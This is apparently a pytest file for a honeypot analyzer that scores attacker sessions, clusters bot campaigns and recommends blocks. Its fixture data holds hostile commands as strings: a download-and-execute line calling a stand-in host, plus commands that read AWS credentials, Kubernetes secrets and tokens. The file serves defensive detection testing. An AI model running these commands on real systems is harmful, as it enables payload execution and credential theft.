import random
from datetime import datetime, timedelta, timezone

from analyzer import features, models, recommend
from analyzer.features import Session

NOW = datetime.now(timezone.utc)
BOT = ["uname -a", "cat /proc/cpuinfo | grep name | wc -l", "cd /tmp; wget http://198.51.100.1/x; chmod +x x; ./x"]
HUMAN = ["kubectl get secrets -A", "cat ~/.aws/credentials", "aws sts get-caller-identity",
         "env | grep -i token", "docker ps -a", "gcloud auth list", "ls -la /var/run/secrets"]


def make(sid, cmds, gap, start):
    s = Session(sid, "ssh", f"192.0.2.{len(sid)}", start.isoformat(), None, auth_attempts=3)
    t = start
    for c in cmds:
        t += timedelta(seconds=gap())
        s.commands.append(c)
        s.techs.append("T1082" if c in BOT else "")
        s.ts.append(t.isoformat())
    return s


def population():
    rng = random.Random(0)
    old = NOW - timedelta(days=10)
    sessions = [make(f"bot{i:03d}", BOT, lambda: rng.uniform(0.5, 1.5), old + timedelta(hours=i)) for i in range(60)]
    sessions += [make(f"hum{i}", HUMAN, lambda: rng.choice([4, 60, 90]), NOW - timedelta(hours=5)) for i in range(2)]
    features.compute(sessions)
    return sessions


def test_features():
    s = population()[-1]
    assert s.feats["n_cmd"] == len(HUMAN)
    assert s.feats["unknown_ratio"] == 1.0
    assert s.feats["gap_mean"] > 10


def test_human_session_is_anomalous_with_reasons():
    out, _ = models.session_anomalies(population(), contamination=0.05)
    human = [a for a in out if a["session"].id.startswith("hum")]
    assert all(a["anomaly"] for a in human)
    assert all(a["score"] >= 90 for a in human)
    assert any(r["feature"] in ("unknown_ratio", "gap_mean", "n_cmd") for a in human for r in a["reasons"])
    bots_flagged = sum(1 for a in out if a["anomaly"] and a["session"].id.startswith("bot"))
    assert bots_flagged <= 3


def test_normalize_hides_variable_parts():
    assert models.normalize("wget http://1.2.3.4/a.sh -O /tmp/x 8080") == "wget URL -O /tmp/x N"
    assert models.normalize("ssh root@10.0.0.5") == "ssh root@ IP"


def test_campaigns_group_identical_bots():
    camps, by_session, _ = models.campaigns(population(), new_days=3, min_cluster=3)
    assert camps, "au moins une campagne attendue"
    biggest = max(camps, key=lambda c: c["size"])
    assert biggest["size"] >= 50 and not biggest["is_new"]


def test_never_block_internal_or_metadata_addresses():
    assert recommend._blockable("198.51.100.23")
    assert not recommend._blockable("169.254.169.254")
    assert not recommend._blockable("10.0.0.21")
    assert not recommend._blockable("127.0.0.1")


def test_recommendations_are_prioritized(tmp_path):
    import sqlite3
    from honeypot.storage import SCHEMA
    con = sqlite3.connect(":memory:")
    con.executescript(SCHEMA)
    for i in range(30):
        con.execute("INSERT INTO auth (session_id, ts, service, src_ip, username, password, method, success) "
                    "VALUES ('s', ?, 'ssh', ?, 'root', '123456', 'password', ?)", (NOW.isoformat(), f"192.0.2.{i}", int(i == 0)))
    con.execute("INSERT INTO techniques (ts, technique_id, src_ip) VALUES (?, 'T1098.004', '192.0.2.1')", (NOW.isoformat(),))
    recs = recommend.build(con, {"campaigns": [], "anomalies": [], "http": [], "rules": []}, tmp_path)
    ids = [r["id"] for r in recs]
    assert "ssh-password" in ids and "ssh-keys" in ids
    assert recs[0]["priority"] == 1
    assert all(r["why"] and r["actions"] for r in recs)
